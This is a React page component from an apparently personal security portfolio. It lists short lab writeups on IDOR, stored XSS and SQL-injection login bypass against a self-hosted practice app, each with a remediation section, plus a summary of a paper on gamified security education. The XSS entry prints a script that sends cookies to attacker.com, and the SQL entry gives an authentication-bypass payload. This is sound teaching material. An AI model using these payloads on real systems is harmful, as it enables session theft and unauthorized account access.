import React from 'react';
import { motion } from 'framer-motion';
import { useInView } from 'react-intersection-observer';
import PageTransition from '../components/common/PageTransition';
import SectionTitle from '../components/common/SectionTitle';
import ResearchCard from '../components/research/ResearchCard';
import { Research } from '../components/research/ResearchCard';

const ResearchPage: React.FC = () => {
  const [ref, inView] = useInView({
    triggerOnce: true,
    threshold: 0.1,
  });

  const writeups: Research[] = [
    {
      id: 1,
      title: 'IDOR — Unauthorized Access to Other Users\' Profile Data',
      date: '2025-04-10',
      status: 'published',
      summary: 'Insecure Direct Object Reference in a user profile update endpoint allowed any authenticated user to read and modify another user\'s account data by manipulating the numeric user ID in the request body.',
      abstract: `**Target:** VulnLab (self-hosted practice environment)\n\n**Vulnerability Class:** IDOR / BOLA (Broken Object Level Authorization)\n\n**Severity:** High | CVSS 8.1\n\n**Steps to Reproduce:**\n1. Log in as User A, navigate to /api/profile/update\n2. Intercept the PUT request in Burp Suite — body contains {"user_id": 12}\n3. Change user_id to 11 (another user's ID)\n4. Server returns 200 with User B's full profile data — no ownership check performed\n\n**Impact:** Full account takeover. An attacker can read PII, change email/password, and lock out legitimate users.\n\n**Remediation:** Derive user_id server-side from the authenticated session token. Never trust user-supplied object identifiers for authorization decisions.`,
      link: 'https://github.com/abhishek-khadse/vuln-lab',
    },
    {
      id: 2,
      title: 'Stored XSS — Persistent Script Injection via Profile Bio Field',
      date: '2025-04-18',
      status: 'published',
      summary: 'A stored Cross-Site Scripting vulnerability in the user bio field allowed injecting a persistent malicious script that executed in the browser of every user who viewed the affected profile page.',
      abstract: `**Target:** VulnLab (self-hosted practice environment)\n\n**Vulnerability Class:** Stored XSS (CWE-79)\n\n**Severity:** High | CVSS 8.2\n\n**Payload Used:**\n<script>fetch('https://attacker.com/steal?c='+document.cookie)</script>\n\n**Steps to Reproduce:**\n1. Navigate to /profile/edit, enter XSS payload in the "bio" field\n2. Save — server stores raw HTML with no sanitization\n3. Any user visiting the profile page triggers the script; cookies exfiltrated\n\n**Impact:** Session hijacking for all users who view the infected profile. Admin cookie theft leads to full application compromise.\n\n**Remediation:** Sanitize all user input server-side (use bleach/DOMPurify). Implement a strict Content-Security-Policy (CSP) header to block inline script execution.`,
      link: 'https://github.com/abhishek-khadse/vuln-lab',
    },
    {
      id: 3,
      title: 'SQL Injection — Authentication Bypass via Login Parameter',
      date: '2025-04-25',
      status: 'published',
      summary: 'Classic SQL injection in the login endpoint allowed bypassing authentication entirely using a tautology-based payload, granting admin-level access without valid credentials.',
      abstract: `**Target:** VulnLab (self-hosted practice environment)\n\n**Vulnerability Class:** SQL Injection — Auth Bypass (CWE-89)\n\n**Severity:** Critical | CVSS 9.8\n\n**Payload Used:**\nUsername: admin' OR '1'='1\nPassword: anything\n\n**Steps to Reproduce:**\n1. Navigate to /login\n2. Enter payload in the username field, any string as password\n3. Application constructs: SELECT * FROM users WHERE username='admin' OR '1'='1'\n4. Always-true condition returns first user row — logged in as admin\n\n**Tool Used:** Confirmed manually and automated via SQLmap (--dbs flag exposed full schema)\n\n**Impact:** Complete authentication bypass, full admin access, potential for data exfiltration via UNION-based extraction.\n\n**Remediation:** Use parameterized queries / prepared statements. Never interpolate user input directly into SQL strings.`,
      link: 'https://github.com/abhishek-khadse/vuln-lab',
    },
    {
      id: 4,
      title: 'Research Paper — Gamification in Security Education',
      date: '2025-03-15',
      status: 'published',
      summary: 'Published in IJFMR Journal. Explores how game mechanics (points, leaderboards, challenge-based scenarios) improve engagement and knowledge retention in secure coding training programs.',
      abstract: 'This paper investigates how gamification can enhance cybersecurity education, making complex vulnerability concepts more accessible and engaging. By implementing game-like elements such as points, badges, leaderboards, and narrative-driven challenges, we demonstrate improved knowledge retention and practical application among participants compared to traditional learning methods. The case study focuses on "Btech Gamer," a platform designed to teach secure coding practices and vulnerability identification through interactive scenarios.',
      link: 'https://doi.org/g892qq',
    },
  ];

  return (
    <PageTransition>
      <section className="pt-24 md:pt-32 pb-20">
        <div className="container mx-auto px-4 md:px-6">
          <SectionTitle number="04" title="Vulnerability Writeups & Research" />

          <motion.div
            ref={ref}
            initial={{ opacity: 0 }}
            animate={inView ? { opacity: 1 } : { opacity: 0 }}
            transition={{ duration: 0.5 }}
            className="mb-10 max-w-3xl"
          >
            <p className="text-gray-600 dark:text-gray-400 text-base">
              Documented vulnerability findings from practice environments, CTF challenges, and security research.
              Each writeup follows a structured format: target, severity, reproduction steps, impact, and remediation.
            </p>
          </motion.div>
          
          <div className="space-y-6">
            {writeups.map((item) => (
              <ResearchCard 
                key={item.id} 
                research={item} 
              />
            ))}
          </div>

        </div>
      </section>
    </PageTransition>
  );
};

export default ResearchPage;